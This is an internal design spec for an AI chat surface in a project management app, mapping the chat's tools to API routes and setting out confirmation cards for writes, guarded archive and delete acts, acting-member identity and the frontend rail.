# Projects · the AI chat — WS-27bm

**Status: ACTIVE. S1 (the reads) and S2 (the daily writes) built
2026-09-22. S2b (the rest of class B), S3 (the guarded acts) and S4 (the
workflows, the views and the forms) and S5 (the rest of the manifest)
built 2026-09-23. S6 (navigation and the frontend-tool dispatcher) built
2026-09-23. The visual review ran 2026-09-23 (§4.2). S7, the team
intelligence slices, was designed 2026-09-23 (§13). S7a (capacity) was built
2026-09-23. S7b (fit and rebalancing), S7c (conflicts) and S7d (plan with
capacity, no phases) were built 2026-09-24. S8 (documents and downloads
from the chat, §14) was built 2026-09-24. S9 (entity pills in the chat, §15)
was built 2026-09-24. S7e (on-the-fly analysis, §13.7) was built 2026-09-24.
S10 (chat follow-ups, §16) was built 2026-09-25. S11 (the Forecast reads the
schedule, §17) was built 2026-09-26. S12 (follow-ups, §18) was built
2026-09-28. S13 (message integrity, §19) was built 2026-09-28. S14 (no
forged agent rows, §20) was built 2026-09-28. S15 (chat is saved on
production, §21) was built 2026-09-29. S16 (every deploy proves that chat
saves, §21.10) was built 2026-09-29. H-204 (a box timer runs the smoke,
§21.10) was built 2026-09-29. H-201 part 1 (§21.13), part 2 (the
artifact routes, §21.14), part 3 (a tenant dir for a shared agent,
§21.15) and part 4 (a per-run artifact context, §21.16) were built
2026-09-30. The owner answered the three
questions of §12 on 2026-09-29 (D-PM-35 accepted, D-PM-40 decided).
D85 reverses O1 of S7e on 2026-10-03: code over member data runs only in
the sandbox, and until then projects-assistant holds no `run_script` and no
`code_task` (§13.7). WS-43u (D86) built the instructions for code on
2026-10-04, dark: a run that holds `run_command` reads the sandbox rules,
and a run without it keeps the ban (§13.7). H-229 (chat attachments, read
on the platform, §22) was built 2026-10-04: projects-assistant reads an
attached `.docx`, PDF or text file again, and no code runs. The security
fix of §14.8 (a remote image in agent Markdown loads only on a click) was
built and deployed on 2026-10-04 (PR #618). H-227 (§22.9) was built
2026-10-04, in review: the uploads and the S8 documents of the chat are
private to their thread. §24.9 (a card keeps its place in the stream, and
a recommended option says so) was built 2026-10-09 on a branch, not
merged. §21.18 (a NUL in a tool result fails no save) was built
2026-10-09. §14.9 (a file link opens the viewer, never raw text) was built
2026-10-16, on a branch. §14.10 B1 (`make_report`: a report as a chat card, a file
and a PDF) was built 2026-10-16. §14.10.9 B3 (`crm_report` and
`render_report` make a kept report by code) was built 2026-10-16. §24.9.1 (a
card of questions says why Submit is off) was built 2026-10-17, on a
branch. §26 (a plan row with no owner is an unassigned task, and one card
approves many tasks) was built 2026-10-17, on a branch. §20.9 (a reply
never draws above its prompt, task 4146) was built 2026-11-28, on a
branch. §21.19 (a member of one org cannot control a live run of another
org, task 4831) merged as da5a6cf012 (PR 3379). §21.19 "The read door"
(a member of one org cannot replay the stream of a run of another org, task
4838) merged as f778c59a36 (PR 3388). §21.19 item 8 (the inner checks of
task 4922, slice 2b-1 of task 4348) merged as 8571304d9d (PR 3497). §21.19
item 9 (the org keyword and the holder first, task 5003, slice 2b-2a of task
4348) merged as b8a04e7ce7 (PR 3549). §21.19 item 10 (the run keys under the
org, task 4923, slice 2b-2b of task 4348) was built 2026-12-08, on a
branch. §24.13 (the step lines of a long turn, task 5843) was built
2026-12-09 on branch `chat-narration-5843`, dark behind
`CHAT_STEP_NARRATION_ORGS`. §21.20 (a new chat is not a chat of
another org, task 5635) was built 2026-12-08, on a branch.** §10 says which
slice each part belongs to. §4.4 lists what the chat reuses, file by file.

The design was verified against the tree on 2026-09-22. Every "already
there" claim was re-derived from the code, not from a write-up. Each anchor
carries a file name and a line number. A later reader can check them again.

**Owner directive:** 2026-09-22, "I want the AI chat fully functional for the
project app". In the same session: "continuously update the AI chat so
that we consider new features and abilities of the project app".

**Board row:** WS-27 · **ticket WS-27bm** · **owning spec:** this file.

**Parent spec:** `project_management_app.md` §6.4 names a `skill-projects`
tool family. That family does not exist. This spec builds it.

**Companions:** `generative_ui_2.md` (the HITL and UI doctrine) ·
`crm_app.md` WS-26d-write (the write-tool precedent this copies) ·
`org_access_control.md` §8d (why the chat cannot delete yet).

---

## 1. The answer, in one screen

**The chat is a thin surface over three seams that already exist.** It adds no
transport, no second chat component, no second authorization rule and no
second confirmation mechanism.

| It reuses | Where it is | What the chat adds |
|---|---|---|
| The chat component and its stream | `src/components/AgentChat.tsx` · `POST /agent/run/stream` (`routes/agent.py:1739`) | One rail, pinned to a new agent name |
| The confirmation card | `acb_skills/ask_tools.py:345` `request_confirmation`, fail-closed | A card before every write, with the counts read first |
| The Projects API and its rules | `routes/projects/*`, 130 routes, one visibility model | Tools that call those routes **as the acting member** |
| The agent shape | `apps/agents/agent-crm/agents.py` | `apps/agents/agent-projects/` + `apps/skills/skill-projects/` |
| The per-app cards | `src/components/tasks/TaskToolCards.tsx` | `src/components/projects/ProjectToolCards.tsx` |
| The sidebar slot | `src/app/projects/lib/projectApps.ts:65-72`, `launch: "preview"` | The slot goes `live` behind a flag |

**Three guards protect a write, and each one is a different thing.**

1. **The route decides authority.** The tool calls the gateway with the
   member's own identity, so the route's rule answers, and there is one rule.
2. **The tool class decides the ceremony.** A read has none. A reversible
   write shows one card. A hard-to-reverse act shows a card that carries the
   counts, and it can never be batched or pre-approved.
3. **The card decides consent.** No card, no write. A run with nobody there to
   answer writes nothing (`ask_tools.py:446-448`).

**The chat cannot hard-delete a project or a task.** The delete route has no
authority rule today (H-121, WS-40). A chat tool over it would let any reader
destroy a space, with a card as the only brake. Archive is the chat's remove
verb until WS-40 answers who may delete. §5.4 records this as D-PM-35.

**The chat keeps pace with the app by a fence, not by memory.** Every Projects
route is either mapped to a tool or excluded by name with a reason.
`tests/unit/test_projects_chat_coverage.py` fails on the first route that is
neither. §7 is the design.

---

## 2. Scope and non-goals

**In scope.** A member opens the Projects app, opens the chat, and can
understand, create, update and organise projects, tasks and their details by
talking. Five built-in workflows: plan a project from a goal, a status report,
the weekly report, a stuck review, and "my work" triage.

**Not in scope.**
- A second chat surface. The main chat app at `/chat` sees the same sessions,
  because the session store is shared by agent name.
- Hard delete of a project or a task. D-PM-35, until WS-40.
- A grant write. The chat may propose a grant, and a person applies it in
  the app. D-PM-40.
- Sending a report by email from the chat. Recipients and the schedule stay
  in the Reports app, and arming the schedule is owner-gated (§9.12.8).
- Assign-to-AI as a product feature. Parked by the owner (§9.12.10). This spec
  builds the `skill-projects` family that feature will later need, and nothing
  more.
- A second status vocabulary, a second grant mechanism, a second read cache.
- Product copy in STE. Owner decision 2026-08-26, `docs/style_ste.md` §1.

---

## 3. What a member can do — the workflow

The verbs below are grouped by what they cost to undo. That grouping is the
tool class in §5.2, so the ceremony a member sees follows from this table.

### 3.1 Understand — reads, no ceremony

| Ask | Tool | Route it calls |
|---|---|---|
| "What is in this space?" | `projects_tree` | `GET /projects/tree` |
| "How is Marketing doing?" | `project_summary` | `GET /projects/nodes/{id}/summary` |
| "Find the extruder task" | `find_tasks` | `GET /projects/search`, `GET /projects/tasks?q=` |
| "Show me open tasks due this week for Ayush" | `list_tasks` | `GET /projects/tasks` with the filter set the app uses |
| "Tell me about #142" | `task_detail` | `GET /projects/tasks/{id}` + `/timeline` + `/relations` |
| "What is mine?" | `my_work` | `GET /projects/assigned-to-me`, `GET /projects/my/inbox` |
| "Who could take this?" | `people_for` | `GET /projects/assignees`, `GET /projects/people/names`, `GET /projects/people/reach` (a card reads it, task 3636) |
| "What statuses does this project use?" | `vocabulary` | `GET /nodes/{id}/statuses`, `/types`, `/tags`, `/fields` |
| "Where is work stuck?" | `analytics_stuck` | `GET /projects/analytics/stuck` |
| "Who is overloaded?" | `analytics_load` | `GET /projects/analytics/load` |
| "Are we getting faster?" | `analytics_throughput` | `GET /projects/analytics/throughput` |
| "What did we finish last week?" | `analytics_finished` | `GET /projects/analytics/finished` |
| "What is due?" | `analytics_outlook` | `GET /projects/analytics/outlook` |
| "Who has the hours for this?" (S7a) | `team_capacity` | `GET /projects/analytics/capacity` |
| "Render the weekly report" | `report_render` | `GET /projects/reports/{id}/render` |
| "Does this repeat?" | `recurrence` | `GET /projects/tasks/{id}/recurrence` |
| "Show me my view of #142" | `my_task` | `GET /projects/my/tasks/{id}` |
| "What is on the calendar this week?" | `calendar` | `GET /projects/calendar`, `GET /projects/my/calendar` |
| "What is waiting in intake?" | `intake_queue` | `GET /projects/intake` |
| "Anything for me?" | `notifications` | `GET /projects/notifications` |
| "Who watches this?" | `watchers` | `GET /projects/tasks/{id}/watchers`, `GET /projects/nodes/{id}/watchers` |
| "Which views does this project have?" | `project_views` | `GET /projects/nodes/{id}/views` |
| "Who can see this project?" | `project_access` | `GET /projects/nodes/{id}/grants` |
| "What contexts do I use?" | `my_contexts` | `GET /projects/my/contexts` |

Every number a read returns is a **server aggregate**. The tool never sums a
page of tasks in the agent. §9.12.7 gives the reason. The list is paginated,
and a count of one page looks right and is wrong.

**`find_tasks` searches the title and the description** (owner request,
2026-10-13). The rule is in `project_management_app.md` §11.18. Each word
must be in the title or in the description. Title hits rank first. A
description hit prints one more line, `description match: «…»`, after its
`full_id` line. That line holds at most 160 characters around the match.
So the agent does not open tasks one at a time to search descriptions.

Why this record exists: the tool text said "words in the title". The
agent then told the owner that a description is not searched, and offered
to open 120 tasks one at a time. The route matched descriptions all along.
`test_find_tasks_says_it_searches_descriptions` fails if the tool text
loses the description again.

### 3.2 Create and update — reversible writes, one card

| Ask | Tool | Route it calls | Why it is reversible |
|---|---|---|---|
| "Add a task: call the vendor about the quote" | `create_task` | `POST /projects/tasks` | Archive undoes it |
| "Rename it, set due Friday, priority high" | `update_task` | `PATCH /projects/tasks/{id}` | The timeline holds a revert |
| "Move it to In progress" | `set_status` | `PATCH /projects/tasks/{id}` (status by name) | Any status may be set again |
| "Assign it to Priya" | `assign` | `PUT /projects/tasks/{id}/assignees` | Reassign |
| "Comment: waiting on legal" | `comment` | `POST /projects/tasks/{id}/comments` | Soft delete by the author |
| "Break it into three steps" | `add_subtasks` | `POST /projects/tasks` × n, `parent_task_id` | Archive |
| "It is blocked by #140" | `link_tasks` | `POST /projects/tasks/{id}/links` | `DELETE …/links/{id}` |
| "Move it into the Q4 project" | `move_task` | `POST /projects/tasks/move/preview`, then `/move` | Move back |
| "File my inbox into the right projects" | `file_tasks` (§28) | The routes of `move_task`, one task at a time | Move back |
| "Link these six tasks in order" | `link_tasks_batch` (§28) | The route of `link_tasks`, one link at a time | `DELETE …/links/{id}` |
| "Watch this task for me" | `watch` | `PUT /projects/tasks/{id}/watch` | Unwatch |
| "Defer it to Monday" | `defer` | `POST /projects/tasks/{id}/defer` | Per-member overlay, mine |
| "Make a project called Q4 launch under Marketing" | `create_project` | `POST /projects/nodes` | Archive |
| "Rename the project" | `update_project` | `PATCH /projects/nodes/{id}` | Rename back |
| "Bring the archived task back" | `unarchive_task` | `POST /projects/tasks/{id}/unarchive` | It is the undo |
| "Save this as a weekly report" | `report_save` | `POST /projects/reports` | `DELETE /projects/reports/{id}` |
| "Add a Blocked status" | `create_status` | `POST /projects/nodes/{id}/statuses` | An empty lane costs nothing. Delete is guarded |
| "Rename the lane to In review" | `update_status` | `PATCH /projects/statuses/{id}` | Rename back |
| "Add a Bug type" | `create_type` | `POST /projects/nodes/{id}/types` | Delete is guarded, and tasks keep existing |
| "Make Bug the default type" | `update_type` | `PATCH /projects/types/{id}` | Set another default |
| "Add a Customer field" | `create_field` | `POST /projects/nodes/{id}/fields` | Delete is guarded |
| "Add the option Enterprise" | `update_field` | `PATCH /projects/fields/{id}` | Drop the option while nothing holds it |
| "Register a tag called urgent" | `create_tag` | `POST /projects/nodes/{id}/tags` | Delete is guarded |
| "Rename the tag to p0" | `update_tag` | `PATCH /projects/tags/{id}` | Rename back. Every task follows, and the card says how many |
| "Fix the typo in my comment" | `edit_comment` | `PATCH /projects/comments/{id}` | Edit again. The author only |
| "Repeat this every Monday" | `set_recurrence` | `PUT /projects/tasks/{id}/recurrence` | `DELETE` stops it. The task stays |
| "Note to self: renew the domain" | `create_personal_task` | `POST /projects/my/tasks` | Archive. Nobody else sees it |
| "File this as Someday for me" | `set_my_overlay` | `PATCH /projects/tasks/{id}/personal` | Per-member overlay, mine |
| "Capture this into intake for Ops" | `capture_intake` | `POST /projects/intake` | Decline it. No project named means the member's own personal project, or a refusal |
| "Accept the vendor task" | `triage_intake` | `POST /projects/intake/{id}/accept`, `decline`, `duplicate`, `snooze`, `undo-duplicate` | Decline and duplicate archive, and the card says so. `unarchive_task` restores a decline. `undo_duplicate` puts a duplicate back in the queue |
| "Save this as a view called Mine" | `save_view` | `POST /projects/nodes/{id}/views`, `PATCH /projects/views/{id}` | Rename back. Delete is guarded |
| "Clear my notifications" | `mark_notifications_read` | `POST /projects/notifications/read` | The bell refills |

**Note (2026-10-29, owner-approved).** The Projects specialist now follows the same rule. A new task with no project named is the member's private task, made with `create_personal_task`. An open project keeps its tasks.

**A vocabulary row is named, never numbered.** The member says "the Blocked
lane". The tool reads the project's own list and resolves the name the way a
status is resolved: every case-insensitive match, never the first. Two
matches is a question for the member. The card names where the row lands.
A type, a field or a tag lands on the tree's root, so the card names the root
and every project under it. A status lands on the node that owns the set,
because a subproject may inherit its lanes from a parent. An org-wide row is
named as such, and an org-wide tag rename carries no count, because the list's
count is scoped to one tree and the rename is not.

**A batch is one card.** A plan that creates one project and twelve tasks
shows one card that lists all thirteen rows. Twelve cards would train the
member to click through, which defeats the card.

**The card names the row.** Before a write that targets an existing row, the
tool reads the row so the card can say its title and its project. A card that
reads "update task 8f3c…" is a signature bought under a misdescription.
WS-26d-write decision 1 is the precedent, and its test shape is the fence:
every call before the card is a `GET`.

### 3.3 The guarded acts — hard to reverse, one card each, never batched

| Ask | Tool | Route it calls | What the card carries |
|---|---|---|---|
| "Archive this project" | `archive_project` | `POST /projects/nodes/{id}/archive` | Subtree count, open-task count, the name |
| "Archive the task" | `archive_task` | `POST /projects/tasks/{id}/archive` | Title, status, open subtask count |
| "Restore the project" | `unarchive_project` | `POST /projects/nodes/{id}/unarchive` | The rows it will clear |
| "Merge #12 into #9" | `merge_tasks` | `POST /projects/tasks/{id}/merge` | Both titles, what moves |
| "Set all of these to Done" | `bulk_update` | `POST /projects/tasks/bulk` | The exact ids and the change |
| "Move the folder into Ops" | `move_project` | `POST /projects/nodes/{id}/move` | The subtree, the new parent |
| "Delete the Blocked status" | `delete_status` | `DELETE /projects/statuses/{id}?move_to=` | Count in use (the statuses read's per-lane `counts`, the route's own number), the target |
| "Use the parent's statuses" | `set_status_set` | `POST …/status-set/preview`, then `…/status-set` | The preview's counts: moving, completing, reopening |
| "Delete the tag" | `delete_tag` | `DELETE /projects/tags/{id}` | `GET /tags/{id}/impact` first |
| "Merge the tag into p0" | `merge_tags` | `POST /projects/tags/{id}/merge` | The source's task count, both names |
| "Delete the type" | `delete_type` | `DELETE /projects/types/{id}` | The tree it clears from. No read counts the tasks, so the receipt carries the route's number |
| "Delete the field" | `delete_field` | `DELETE /projects/fields/{id}` | The key and the tree. No read counts the values, so the receipt carries the route's number |
| "Undo that change" | `revert_activity` | `POST /projects/activities/{id}/revert` | Each field as now → restored |
| "Delete my comment" | `delete_comment` | `DELETE /projects/comments/{id}` | The comment text. The author only |
| "Delete the view" | `delete_view` | `DELETE /projects/views/{id}` | The name and type. The receipt carries the cascade counts |
| "Delete the report" | `report_delete` | `DELETE /projects/reports/{id}` | The name and scope |
| "Detach the file" | `delete_attachment` | `DELETE /projects/tasks/{id}/attachments/{id}` | The file name. The bytes stay |

Three rules bind every row of this table.

1. **One act, one card.** The tool refuses a list. A member who wants five
   projects archived answers five cards.
2. **No pre-approval.** "Archive it without asking" is not an argument the
   tool accepts. Neither the agent, the persona, nor an earlier answer in the
   session can skip a class C card.
3. **The counts come from the route, before the write.** Archive and delete
   routes already read their counts first (`tree.py:934-936`, R7/R8). The card
   shows those numbers, so the member signs what the server will do.

**How S3 built it** (`skill_projects/guarded.py`). The card's first line after
the fixed note is `impact: …`. Where a read exists, the line carries its
numbers: the summary and the tree for an archive (what the member can see,
and the card says so), the statuses read's per-lane counts for a status, the
impact read for a tag and a tag merge, the preview for a status set. Where no read
exists (a type's tasks, a field's values, a view's positions), the line names
the scope and says the receipt carries the count the route reports. A tool
that takes one row refuses a comma-separated list before any read
(`_many`). `bulk_update` and `merge_tasks` take a selection because the route
does it in one transaction. Both cap it at 50 and name every task. A bulk
`delete` action is refused (D-PM-35). `test_projects_agent_writes.py` holds
the three rules: the list refusal, the impact line, and one card per call.

**Not on the chat surface, and the reason.** `DELETE /projects/nodes/{id}` and
`DELETE /projects/tasks/{id}` are hard deletes. `pm_projects` cascades over the
subtree, every task and every grant. Their only guard is read visibility
(`tree.py:938-940`). D-PM-35 keeps them out of the chat until WS-40 lands.

### 3.4 The built-in workflows

Each workflow is a **prompted sequence over the tools above**, not a new
endpoint. The agent's instructions carry the sequence. The tools carry the
guards. A workflow cannot reach a write that its tool class forbids.

**How S4 built it.** Three tools carry the steps a prompt alone would get
wrong. `propose_plan` (`forms.py`) validates every task for the four
fields, draws the plan as a `planCard` with `hitl`, and after the member's
submit creates the project and every task as one batch under one card.
`status_report` (`views.py`) reads the summary, the stuck, load and outlook
routes, flags each child project and draws a `statDashboard`. `edit_task`
and `edit_project` draw a `formCard` with the row's values and pass the
changed fields to `update_task` or `update_project`, so the card those tools
show is the consent. The views (`render_timeline`, `render_board`,
`render_tasks`, `render_report`) read through their composite's routes and
draw one template each. W4 and W5 stay instructions over the tools.

**W1 · Plan a project from a goal.** Carried forward from the CommandCenter
`agent-project-manager` satellite repo (`.github/skills/project-planning`).

1. The member states a goal and a deadline.
2. The agent reads the space (`projects_tree`), the vocabulary, and the
   people (`people_for`).
3. The agent proposes tasks, owners, dates and dependencies as a `planCard`
   (`emit_generative_ui`, `hitl: true`, inline — the rail has no panel host).
   Each task has a verb-plus-object title, an owner, an effort estimate and
   a date. A task that lacks one of the four is not proposed.
   ⚠️ **Amended 2026-10-17 (§26).** The owner is optional. A task with no
   owner is an unassigned task, and the agent does not ask for one.
4. Priority score is `impact × urgency × effort`, each 1 to 5, shown in each
   task's open row and never stored. It is a sorting aid, not a field.
   ⚠️ **Amended 2026-10-18 (§27).** The line at rest leaves it out.
5. The agent names three ways the plan fails, before it asks for approval.
   That step was the satellite skill's inversion check, and it stays.
6. On approval, `create_project` and `create_task` run as **one class B
   batch**, one card, every row listed.

**W2 · Status report.** Carried forward from `.github/skills/project-tracking`.

- Scope is a node or the portfolio. The agent reads `analytics_stuck`,
  `analytics_load` and `analytics_outlook`.
- Every project gets one of three flags, from the server's reads. **Blocked**:
  a task in it has an open blocking link (the stuck read names the task's
  project). **At risk**: it has overdue work, or the stuck read's overdue
  list names it. **On track**: neither. The load read's top holder is named
  in the report's Load section, not folded into a flag. *(As built in S4.
  The draft said "due within 3 days with no status change in 7 days", which
  no route answers per project.)*
- The output is a `statDashboard` inline card and a Markdown artifact
  (`write_artifact`) the member can open in the side panel.
- The agent offers to comment on each at-risk task. Each comment is a class B
  write in one batch card.

**W3 · The weekly report.** The Reports app owns the numbers (§9.12.8). The
chat finds or saves a definition (`report_save`, class B) and renders it
(`report_render`). It never computes a second set of numbers, and it never
sends.

**W4 · Stuck review.** `analytics_stuck` for the scope, then one question per
stuck task: move it, reassign it, comment, or leave it. Each answer is a
class B write, batched into one card at the end of the review.

**W5 · My work triage.** `my_work`, then the member's own overlay only:
`defer`, `watch`, `complete`. No shared field changes without a card.

---

## 4. Where it runs — the seams, and what is new

### 4.1 Backend — one agent, one skill package

```
apps/agents/agent-projects/
  config.json        runtime "maf" · skill_repos ["skill-projects"] · tool_scope
  instructions.md    the workflows in §3.4, the rules in §5, the data fence
apps/skills/skill-projects/
  skill_projects/
    manifest.py      every /projects route → tool, class, or an exclusion
    client.py        the gateway client, copied from agent-crm (identity, verbs, paths)
    reads.py         class A tools
    views.py         class A tools that draw a template (S4)
    writes.py        class B tools
    forms.py         class B tools over an editable card (S4)
    guarded.py       class C tools
```

**Identity is the acting member, and nothing else.** The client sends the
internal bearer and `X-User-Email` from the per-run ContextVar the executor
binds (`agent-crm/agents.py:93-104`). A run with no attributed user gets no
header and the gateway refuses. That answers the one design question §6.4
left open. The chat path runs as the member, and the route's rule is the
authority.

`EffectiveAccess.intersect()` is for the assigned-agent path
(`agent_dispatch.py`), which runs under `agent:<name>`. The two paths share
the skill package and differ only in who they act as.

**The verb is bounded in the client.** `_ALLOWED_METHODS` holds `GET`, `POST`,
`PATCH`, `PUT` and `DELETE`, and every `DELETE` path is listed by literal in
`manifest.py`. The two hard-delete routes are not in that list, so no tool can
reach them even by mistake. The path is bounded the way `_record_uuid` and
`_entity_slug` bound it in the CRM agent (`agents.py:23-30`).

**Names, not ids, where a person speaks names.** A status, a type, a tag and a
person are given by name. The tool resolves the name against the project's
own vocabulary, the way `update_deal_status` resolves a stage. Two rows with
one spoken name is a question for the member, never a first-match pick
(WS-26d-write decision 3).

**Every tool prints `full_id: <uuid>`** for each row it returns, the
`skill-task-gtd` convention the cards read.

### 4.2 Frontend — one rail, one card file, one persona

```
src/app/projects/components/AssistantRail.tsx     thin wrapper over <AgentChat>
src/app/projects/lib/assistantPersona.ts          the live context, from code
src/components/projects/ProjectToolCards.tsx      the cards, two lines in MessageBubble
src/app/projects/lib/projectApps.ts               "ai-chat" goes live behind the flag
```

**The rail is the Tasks rail, re-pointed.** `AssistantRail.tsx:1-33` in the
Tasks app does four things. The Projects rail does the same four and nothing
else.

- A session list scoped by agent name.
- A persona from the live app state.
- Quick actions into the composer.
- Memory parity with the main chat app.

**Where it mounts.** Two places, one component. The `ai-chat` sidebar slot
(`page.tsx:3024-3029`) shows it full-width. **S1 builds this one.**

An "Assistant" toggle in the board's action row shows it docked, so a member
can talk while the board is open. On a phone the chat is a full scene, like
the email assistant. **BUILT, 2026-09-23.** `lib/chatDock.ts` owns the rules,
and `chatDock.test.ts` is their fence:

- The dock is a 26rem column while `DOCK_QUERY` (`80rem`, Tailwind's `xl`)
  matches. Below that width the page mounts no rail, and the toggle opens the
  full slot. On a phone, the sidebar's AI chat entry opens the slot as a full
  scene.
- The dock and the docked task panel share one right-hand column. While a task
  holds it, the chat hides and stays mounted, so a streaming reply keeps
  streaming. A full-width task panel is an overlay and hides nothing.
- The toggle is pressed only while the column is on screen. While a task holds
  the column, a press closes the task and shows the chat.
- A space, a folder, Analytics and Reports keep the dock, because the chat's
  own navigation goes there in the middle of a reply. Only the `ai-chat` slot
  removes it, so the member never sees two chats.
- Each browser remembers the choice in `localStorage`, as `panelMode.ts` does.
- A write receipt reloads the board only if it finished in the last minute
  (`isFreshReceipt`). A receipt replayed from history does not reload it.

While the slot is open the tree highlights no node. So the rail header names
the scope itself, and the persona says "current scope", not "looking at".
The persona carries no `view` in the slot, because the member sees the chat
and no canvas.

**The persona carries the member's place, as data.** The selected node and
its level, the view and its filters, the open task id, the bulk selection ids,
today's date and the member's timezone. Every title is quoted as data with the
fence sentence the Tasks persona uses (`taskAssistantPersona.ts:47-55`). The
persona also carries whether the member holds `projects:settings:write`, so the
agent can say "ask your admin" instead of trying and failing.

**The cards.** `ProjectToolCards` is inert unless a message carries a
`skill-projects` tool, so the same cards render in the main chat app. Five
kinds. **S1 builds `TaskListCard` and a titled text card for every other
read.** `PlanCard` and `ReportCard` are S4, `ActionResultCard` is S2.

| Card | For | Action |
|---|---|---|
| `TaskListCard` | `list_tasks`, `find_tasks`, `my_work` | A row opens the task panel by `?task=` |
| `SummaryCard` | `project_summary`, the five analytics reads | Opens the node, or the Reports app (the Analytics app until R5f of `projects_reports.md`) |
| `planCard` (template) | W1's proposal, editable, before approval | Submits the edited plan back to `propose_plan` |
| `timeline`, `taskBoard`, `dataGrid`, `reportCard` (templates) | `render_timeline`, `render_board`, `render_tasks`, `render_report` | The timeline's title opens its task. A board card and a table row open their task. The report's title opens the Reports app |
| `formCard` (template) | `edit_task`, `edit_project` | Submits the edited fields back to the tool |
| `ActionResultCard` | Every write | Says what changed, links the row. A done class C act wears the warning tone, and every other done write wears success. `GUARDED_TOOLS` names the class C tools, and `test_the_cards_know_every_guarded_tool` holds it equal to the manifest. Built 2026-09-23 |

**Since 2026-10-08, a read's card draws inside its step.** The cards above
for a READ open from the working trail, and never draw after the answer. Only
a write's receipt and a failed view draw in the flow. §24 is the rule of
record.

**The generic card is the default.** A tool the card file does not know
renders as `ActionResultCard` from its class. A new tool never renders as
raw text, and it never needs a card file change to ship. §7.3 depends on this.

**Frontend tools, navigation only.** Through `useFrontendTool`
(`src/hooks/useFrontendTool.ts`): `open_task(id)`, `open_project(id)`,
`open_app("analytics" | "reports")`, `set_filter(...)`. None writes data.
**Built in S6 (2026-09-23).** The platform had the registry and no way
to reach it: the model's tools are server-side. `acb_skills.frontend_tools`
is the dispatcher. A skill tool pushes one CUSTOM `frontend_tool` event onto
the run's stream, and `AgentChat` runs the registered handler once per event
id. The Projects page registers `projects.open_task`, `projects.open_project`
and `projects.open_app`. The model reaches them through `open_in_app`, which
reads the row first and always returns the link as well. The result says
"asked", not "opened": the run cannot see whether a Projects page consumed
the event. A dispatch is kept off the stored message and runs once per event
id, across a reload. `set_filter` is not
built. The page's filter state has no stable shape to hand a model yet.

**Since R5f of `projects_reports.md` (2026-09-29), the Analytics app is gone.**
`open_in_app` still accepts `analytics`, and it opens `reports`. The link is
`/projects?app=reports`. `resolveAppLink` in `lib/projectApps.ts` maps the old
id for the `?app=` link and for `projects.open_app`.

**The visual review (2026-09-23).** The rail and every card were rendered in
a browser, in dark and light mode, at compact density, under a changed accent
and at phone width. It found five defects, all fixed. The board's view tabs
sat above the chat, because the chat pane was missing from the rule that
hides them for Analytics and Reports. Two headers both said "AI chat", so the
rail's header now names the scope it answers about. Two sets of suggestions
competed, so the four prompts are now the shared chat's own "Try asking"
pills, the pattern the main chat and the email assistant use. The receipts
showed the model's «guillemet» fence, the `full_id:` lines and raw routes,
so they now show plain words. The timeline coloured a comment with the
member's accent, so its dots now use the categorical ramp.

**The second UX review (2026-09-23, owner report).** A browser rig replayed
the events the real view tools emit, with a Markdown answer, a file, and a
class B and a class C receipt. It found five defects, and all are fixed.

- **The chat was bound to one project.** It now reaches everything the member
  can see. The header's "Chat about" picker (`lib/chatScope.ts`) sets a focus,
  which is a hint and never a boundary. The focus follows the tree until the
  member picks, and then it holds. The persona tells the model to find any
  other project the member names, and to answer a general question across
  everything.
- **"Open task" stayed in the chat.** A card's link opened the task panel
  beside a full-width chat, and the project never showed. Now the page leaves
  the chat slot, selects the task's project, opens the task, and docks the
  conversation.
- **Each view showed twice.** The template drew, and then a text card showed
  the same facts. For the status report that text was raw Markdown source. A
  view tool's text is for the model, so `VIEW_TOOLS` hides its card once the
  tool is done.
- **A file had no side panel.** "Open in side panel" on a Markdown file
  wrote to a store that only the chat page drew. The Projects page now mounts
  `SidePanelEditor`, which draws nothing until a file is open.
- **Raw data leaked.** The "Interactive view" fold repeated the file event as
  JSON, and the cards showed `project_id` values and activity ids. The fold
  now hides file events, and the cards strip both kinds of id.

**The board follows the chat.** A receipt card that reports a done write
fires `cc-projects-changed` once, and the Projects page reloads the selected
project. The chat never reaches the page's state. That event is the one
seam, and it is the reason an edit from the chat shows on the board without
a click.

**Quick actions.** Four composer suggestions, scoped to the selected node.
They read "What is stuck here?", "Summarise this task", "Plan a project from
a goal" and "Weekly report for this space".

### 4.3 The flag

`NEXT_PUBLIC_PROJECTS_CHAT` on the frontend flips the `ai-chat` slot from
`preview` to `live` and shows the rail toggle. Default OFF. The agent is
registered on the backend whether or not the flag is on. The main chat app can
reach any registered agent, so a member with `feature:projects` and
`feature:chat` may already talk to it there. There is no backend flag, because
the routes the tools call are the routes the app already serves.

### 4.4 What the chat reuses, file by file

The owner's rule for this build: extend the chat and AG-UI stack that exists,
never a second one. This table is the audit. Every row names the file the
chat reuses and the file that reuses it. A new seam would be a new row with
nothing in the first column.

| Existing piece | Where it lives | What reuses it |
|---|---|---|
| The chat component, streaming, reconnect, persistence | `src/components/AgentChat.tsx` · `src/hooks/useAgentChat.ts` | `AssistantRail.tsx` mounts it, as the Tasks and email rails do |
| The AG-UI stream | `POST /agent/run/stream` (`routes/agent.py`) · `src/app/api/agent/chat/route.ts` | Untouched. The agent is one more name on it |
| The confirmation card | `acb_skills/ask_tools.py::request_confirmation` · `src/components/ConfirmationCard.tsx` | Every class B tool, through `writes.py::_confirm` |
| The per-app card slot | `src/components/MessageBubble.tsx` (beside `EmailToolCards`, `TaskToolCards`) | `ProjectToolCards.tsx` |
| The tool-card chrome and dismiss | `src/components/ToolCardShell.tsx` · `src/lib/dismissedTools.ts` | Every Projects card |
| The session store | `src/lib/sessions.ts` | The rail's session list, scoped by agent name |
| The memory hook | `src/hooks/useChatMemories.ts` | The rail, for parity with the other assistants |
| The risk annotations and the permission policy | `acb_skills/tool_annotations.py` · `permission_policy.py` | Every tool is annotated. The policy defers to the card |
| The acting-member identity | The run ContextVar the executor binds (`memory_tools._get_memory_user_id`) | `client.py::current_user_email` |
| The gateway client shape and its refusals | `apps/agents/agent-crm/agents.py` | `client.py` copies the verb bound, the path bound and the identity rule |
| The write-tool shape | `agent-crm` WS-26d-write | `writes.py` copies read-then-card-then-write, name resolution, the card budget |
| The registries and the loader | `agent_registry.json` · `routes/agent.py::_AGENT_REGISTRY` · `acb_skills/loader.py` | The agent is registered the way the CRM agent is |
| The activity writer | `routes/projects/core.py::record_activity` | D-PM-36 adds one field to its `meta`, not a second writer |
| The generative UI templates | `emit_generative_ui`, `genUITemplates.tsx` | The agent's `tool_scope` carries it. W1's plan panel is a `formCard` (S4) |
| The design system | `src/components/ui/Button.tsx`, the `--success` and `--destructive` tokens | The rail's controls and the result cards |

**Read alongside.** `generative_ui_2.md` §4 lists the chat as a consumer.
